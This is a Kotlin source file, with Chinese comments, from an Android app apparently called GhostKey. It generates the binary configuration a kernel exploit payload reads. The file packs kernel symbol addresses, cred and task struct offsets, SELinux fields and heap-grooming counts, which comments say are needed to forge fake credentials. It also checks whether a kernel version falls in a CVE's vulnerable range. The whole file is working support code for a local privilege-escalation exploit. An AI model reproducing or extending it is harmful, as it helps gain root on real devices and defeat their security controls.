package com.GhostKey.app.data.ek

import java.nio.ByteBuffer
import java.nio.ByteOrder

/**
 * device.cfg 生成与内核匹配（移植自 ExtractKit ConfigGen.kt，MIT；
 * 字段顺序与 ekcore/runtime_cfg.h 的 load_device_cfg() 严格一一对应）。
 *
 * 许可说明：本文件是 MIT 上游逻辑的移植，编入 GhostKey（MIT）侧；
 * GPL-2.0 仓库（ExtractKit-99491）只贡献档案数据（ServerProfiles → JSON），
 * 其 GPL Kotlin 代码不进入本模块。
 */
object EkConfigGen {

    /** 拼 fake cred 绕不开的锚点（与上游 ANCHOR_SYMBOLS 一致；init_ucounts 可缺）。 */
    val ANCHOR_SYMBOLS = listOf("root_user", "init_user_ns", "init_groups")

    const val CFG_MAGIC = "EXKCFG01"

    /**
     * 生成 payload 运行时读的 device.cfg（38 字段 v1，336 字节）。
     * 缺 do_timer_create / selinux_state 时写 0，payload 自动切 offsets-only；
     * 但锚点缺失直接拒绝（require），与上游一致。
     */
    fun emitCfgBlob(syms: Map<String, Long>, off: EkOffsets, m: EkMeasured): ByteArray {
        require(ANCHOR_SYMBOLS.all { (syms[it] ?: 0L) != 0L }) { "kallsyms 缺 cred 锚点符号" }
        val timerSym = syms["do_timer_create"] ?: 0L
        val staticTimer = if (timerSym != 0L) timerSym + m.timerSiteOffset.toLong() else 0L
        val u64 = listOf(
            staticTimer,
            staticTimer and 0x1FFFFF,
            syms["selinux_state"] ?: 0L,
            syms["panic_on_warn"] ?: 0L,
            syms["root_user"] ?: 0L,
            syms["init_user_ns"] ?: 0L,
            syms["init_ucounts"] ?: 0L,
            syms["init_groups"] ?: 0L,
            off.taskCred.toLong(),
            off.taskComm.toLong(),
            m.taskAllocLow21.toLong(),
            m.taskAllocBytes.toLong(),
            m.taskAllocBytes.toLong(),
            m.credReq.toLong(),
            m.credAlloc.toLong(),
            m.credSiteLow21.toLong(),
            off.itimerSize.toLong(),
            off.itimerNode.toLong(),
            off.itimerHead.toLong(),
            off.itimerElist.toLong(),
            off.itimerFiring.toLong(),
            off.itimerHandling.toLong(),
            off.itimerSize.toLong(),
            off.credUid.toLong(),
            off.credSecurity.toLong(),
            off.credUser.toLong(),
            off.credUserNs.toLong(),
            off.credUcounts.toLong(),
            off.credGroups.toLong(),
            0x1f00L,
            m.selinuxBlobOff.toLong(),
            m.selinuxSidKernel.toLong(),
            0x1ffffffffffL,
            m.ntimers.toLong(),
            m.victimIdx.toLong(),
            (m.paddingSlabs * m.objectsPerSlab).toLong(),
            m.lockers.toLong(),
            m.vmaCount,
        )
        require(u64.size == 38) { "字段数应为 38，实际 ${u64.size}" }
        val ev = intArrayOf(m.evCacheAlloc, m.evCacheFree, m.evPageFree, m.evPageAlloc, m.evPcpuDrain)
        val out = java.io.ByteArrayOutputStream()
        out.write(CFG_MAGIC.toByteArray(Charsets.US_ASCII))
        out.write(byteArrayOf(38, 0, 0, 0))
        val buf = ByteBuffer.allocate(8).order(ByteOrder.LITTLE_ENDIAN)
        u64.forEach { v -> buf.clear(); buf.putLong(v); out.write(buf.array()) }
        ev.forEach { v -> buf.clear(); buf.putInt(v); out.write(buf.array(), 0, 4) }
        return out.toByteArray()
    }

    /** 校验宿主下发的 cfg blob（fail-closed：magic/字段数/长度不符一律拒绝）。 */
    fun isValidCfgBlob(blob: ByteArray?): Boolean {
        if (blob == null) return false
        if (blob.size != 336 && blob.size != 344) return false
        if (String(blob, 0, 8, Charsets.US_ASCII) != CFG_MAGIC) return false
        val count = ByteBuffer.wrap(blob, 8, 4).order(ByteOrder.LITTLE_ENDIAN).int
        return (count == 38 && blob.size == 336) || (count == 39 && blob.size == 344)
    }

    /**
     * calibrate-c 回退专用：从旧 conf 链的 308B v4 blob（KernelProfileSerializer）
     * 生成只含 timer 常量的 calib-only device.cfg。
     *
     * conf 的 timer_link 就是静态 call site 地址（= do_timer_create + site offset，
     * 见 calib.c：slide = site - timer_link），直接当 static_timer_site 用；
     * low21 取低 21 位；itimer_size 取 kitimer_size。其余字段 98937 标定用不到，写 0。
     * timer_link 缺失（0）时返回 null —— 没有锚点就不猜。
     */
    fun calibOnlyCfgFromConfBlob(blob: ByteArray?): ByteArray? {
        if (blob == null || blob.size != 308) return null
        if (String(blob, 0, 4, Charsets.US_ASCII) != "C982") return null
        val buf = ByteBuffer.wrap(blob).order(ByteOrder.LITTLE_ENDIAN)
        val version = buf.getShort(4).toInt()
        if (version != 4) return null
        val timerLink = buf.getLong(16)
        if (timerLink == 0L) return null
        val kitimerSize = buf.getLong(248)
        val fields = LongArray(38)
        fields[0] = timerLink
        fields[1] = timerLink and 0x1FFFFF
        fields[16] = kitimerSize
        val out = java.io.ByteArrayOutputStream()
        out.write(CFG_MAGIC.toByteArray(Charsets.US_ASCII))
        out.write(byteArrayOf(38, 0, 0, 0))
        val b = ByteBuffer.allocate(8).order(ByteOrder.LITTLE_ENDIAN)
        fields.forEach { v -> b.clear(); b.putLong(v); out.write(b.array()) }
        // ev id：98937 标定走 rss_stat trigger + perf 回退，不消费 ev[]；写上游默认值。
        intArrayOf(269, 272, 273, 275, 277).forEach { v -> b.clear(); b.putInt(v); out.write(b.array(), 0, 4) }
        return out.toByteArray()
    }

    /**
     * 内核身份 key：主版本号 + g 后 build 哈希前 12 位（移植上游 kernelKey）。
     * `6.6.118-android15-8-g554929766a0d-abogki…-4k` → `6.6.118-g554929766a0d`
     */
    fun kernelKey(release: String?): String {
        val s = release?.trim()?.lowercase().orEmpty()
        if (s.isEmpty()) return ""
        val ver = Regex("^\\d+\\.\\d+\\.\\d+").find(s)?.value ?: s.take(8)
        val hash = Regex("g([0-9a-f]{8,40})").find(s)?.groupValues?.get(1)?.take(12)
        return if (hash.isNullOrEmpty()) ver else "$ver-g$hash"
    }

    /**
     * CVE-2026-98260 受影响区间（上游披露，移植 isVulnerable）：
     * 5.7 ≤ k < 6.6.158；6.12.* < 6.12.112；6.18.* < 6.18.54；7.2.* < 7.2.8。
     * 认不出的版本不拦（交给后续匹配）。
     */
    fun isVulnerable(release: String?): Boolean {
        val v = parseVersion(release) ?: return true
        val (major, minor, patch) = v
        return when {
            major < 5 -> false
            major == 5 && minor < 7 -> false
            major < 6 -> true
            major == 6 && minor < 6 -> true
            major == 6 && minor == 6 -> patch < 158
            major == 6 && minor == 12 -> patch < 112
            major == 6 && minor == 18 -> patch < 54
            major == 7 && minor == 2 -> patch < 8
            else -> false
        }
    }

    private fun parseVersion(release: String?): Triple<Int, Int, Int>? {
        if (release.isNullOrBlank()) return null
        val m = Regex("^(\\d+)\\.(\\d+)(?:\\.(\\d+))?").find(release.trim()) ?: return null
        val a = m.groupValues[1].toIntOrNull() ?: return null
        val b = m.groupValues[2].toIntOrNull() ?: return null
        val c = m.groupValues[3].toIntOrNull() ?: 0
        return Triple(a, b, c)
    }
}
